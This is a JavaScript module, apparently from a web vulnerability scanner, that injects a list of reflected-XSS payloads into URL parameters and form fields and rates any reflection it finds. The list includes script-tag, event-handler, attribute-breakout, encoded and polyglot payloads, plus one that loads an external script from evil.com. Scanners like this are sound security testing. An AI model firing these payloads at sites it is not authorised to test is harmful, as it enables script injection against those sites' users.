const { fetchPage, makeResult, logRequest } = require('./utils');

const MARKER = 'bH7xPr0be';
const XSS_PAYLOADS = [
    // Basic tags
    { p: `<script>alert('${MARKER}')</script>`, n: 'Script Tag' },
    { p: `<img src=x onerror=alert('${MARKER}')>`, n: 'IMG Onerror' },
    { p: `<svg onload=alert('${MARKER}')>`, n: 'SVG Onload' },
    { p: `<body onload=alert('${MARKER}')>`, n: 'Body Onload' },
    { p: `<video src=x onerror=alert('${MARKER}')>`, n: 'Video Onerror' },
    { p: `<details open ontoggle=alert('${MARKER}')>`, n: 'Details Ontoggle' },
    { p: `<marquee onstart=alert('${MARKER}')>`, n: 'Marquee' },
    // Attribute breakout
    { p: `"onmouseover="alert('${MARKER}')`, n: 'DQ Attr Break' },
    { p: `'onmouseover='alert(String.fromCharCode(88,83,83))`, n: 'SQ Attr Break' },
    { p: `"><script>alert('${MARKER}')</script>`, n: 'Tag Close + Script' },
    { p: `'><script>alert('${MARKER}')</script>`, n: 'SQ Tag Close + Script' },
    { p: `</title><script>alert('${MARKER}')</script>`, n: 'Title Breakout' },
    { p: `</textarea><script>alert('${MARKER}')</script>`, n: 'Textarea Breakout' },
    // Event handlers
    { p: `javascript:alert('${MARKER}')`, n: 'JS Protocol' },
    { p: `data:text/html,<script>alert('${MARKER}')</script>`, n: 'Data URI' },
    // Encoding
    { p: `%3Cscript%3Ealert('${MARKER}')%3C/script%3E`, n: 'URL Encoded' },
    { p: `&#60;script&#62;alert('${MARKER}')&#60;/script&#62;`, n: 'HTML Entity' },
    { p: `<scr<script>ipt>alert('${MARKER}')</scr</script>ipt>`, n: 'Nested Tags' },
    { p: `<SCRIPT SRC=//evil.com/x></SCRIPT>`, n: 'External Script' },
    // Polyglots
    { p: `jaVasCript:/*-/*\`/*\\u0027/*'/*"/**/(/* */oNcliCk=alert('${MARKER}') )//`, n: 'Polyglot 1' },
    { p: `'";!--"<XSS>=&{()}`, n: 'Polyglot Probe' },
    // Template injection
    { p: `{{${MARKER}}}`, n: 'Template {{}}' },
    { p: `\${${MARKER}}`, n: 'Template ${}' },
    { p: `#{${MARKER}}`, n: 'Template #{}' },
    // DOM-based via fragment
    { p: MARKER, n: 'Plain Reflection' }
];

async function scanXSS(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];
    const parsed = new URL(targetUrl);
    const urlParams = [...parsed.searchParams.entries()];

    const testTargets = [];
    if (urlParams.length > 0) {
        for (const [key] of urlParams) testTargets.push({ type: 'url', key, baseUrl: targetUrl });
    }
    if (crawlData && crawlData.forms) {
        for (const form of crawlData.forms.slice(0, 5)) {
            for (const inp of form.inputs) {
                if (['submit', 'button', 'image', 'file', 'hidden'].includes(inp.type)) continue;
                testTargets.push({ type: 'form', key: inp.name, form });
            }
        }
    }
    if (crawlData && crawlData.params) {
        for (const p of crawlData.params) {
            if (!urlParams.find(([k]) => k === p)) testTargets.push({ type: 'discovered', key: p, baseUrl: targetUrl });
        }
    }

    if (testTargets.length === 0) {
        results.push(makeResult('xss', 'No params to test', 'info', 'Add ?param=value to URL'));
        return results;
    }

    const testedKeys = new Set();
    for (const target of testTargets.slice(0, 15)) {
        const tk = `${target.type}:${target.key}`;
        if (testedKeys.has(tk)) continue;
        testedKeys.add(tk);

        for (const { p, n } of XSS_PAYLOADS) {
            try {
                let res;
                if (target.type === 'form' && target.form.method === 'POST') {
                    const data = {};
                    target.form.inputs.forEach(inp => { data[inp.name] = inp.value || 'test'; });
                    data[target.key] = p;
                    res = await fetchPage(target.form.action, { method: 'POST', data, timeout: 8000 });
                } else {
                    const testUrl = new URL(target.baseUrl || targetUrl);
                    testUrl.searchParams.set(target.key, p);
                    res = await fetchPage(testUrl.toString());
                }

                results._requestLog.push(logRequest(target.type === 'form' ? 'POST' : 'GET', target.baseUrl || targetUrl, res.status, res._elapsed, `xss:${n}`));
                const body = typeof res.data === 'string' ? res.data : '';

                // Only flag as high if reflected in scriptable HTML context
                const scriptContext = /<script[^>]*>.*?bH7xPr0be.*?<\/script>|onerror=|onload=|onclick=|<img[^>]*src=.*?bH7xPr0be|<svg[^>]*onload=.*?bH7xPr0be/i;
                if (body.includes(p)) {
                    let sev = 'info';
                    if (scriptContext.test(body)) {
                        sev = n === 'Plain Reflection' ? 'medium' : (n.includes('Polyglot') || n.includes('Template') ? 'medium' : 'high');
                    }
                    results.push(makeResult('xss', `Reflected: ${target.key} (${n})`, sev,
                        `"${target.key}" reflects "${n}" payload${sev === 'info' ? ' (non-dangerous context)' : ' unfiltered.'}`, { parameter: target.key, payload: n, type: target.type }));
                    if (sev === 'high') break;
                } else if (n !== 'Plain Reflection' && body.includes(MARKER)) {
                    results.push(makeResult('xss', `Partial Reflection: ${target.key} (${n})`, 'medium',
                        'Marker reflected but HTML tags/attributes stripped — WAF or filter present.', { parameter: target.key, payload: n }));
                }
            } catch { }
        }
    }

    if (results.filter(r => r.severity && r.severity !== 'info').length === 0) {
        results.push(makeResult('xss', `No XSS in ${testedKeys.size} param(s)`, 'info', `Tested ${XSS_PAYLOADS.length} payloads each.`));
    }
    return results;
}
module.exports = { scanXSS };
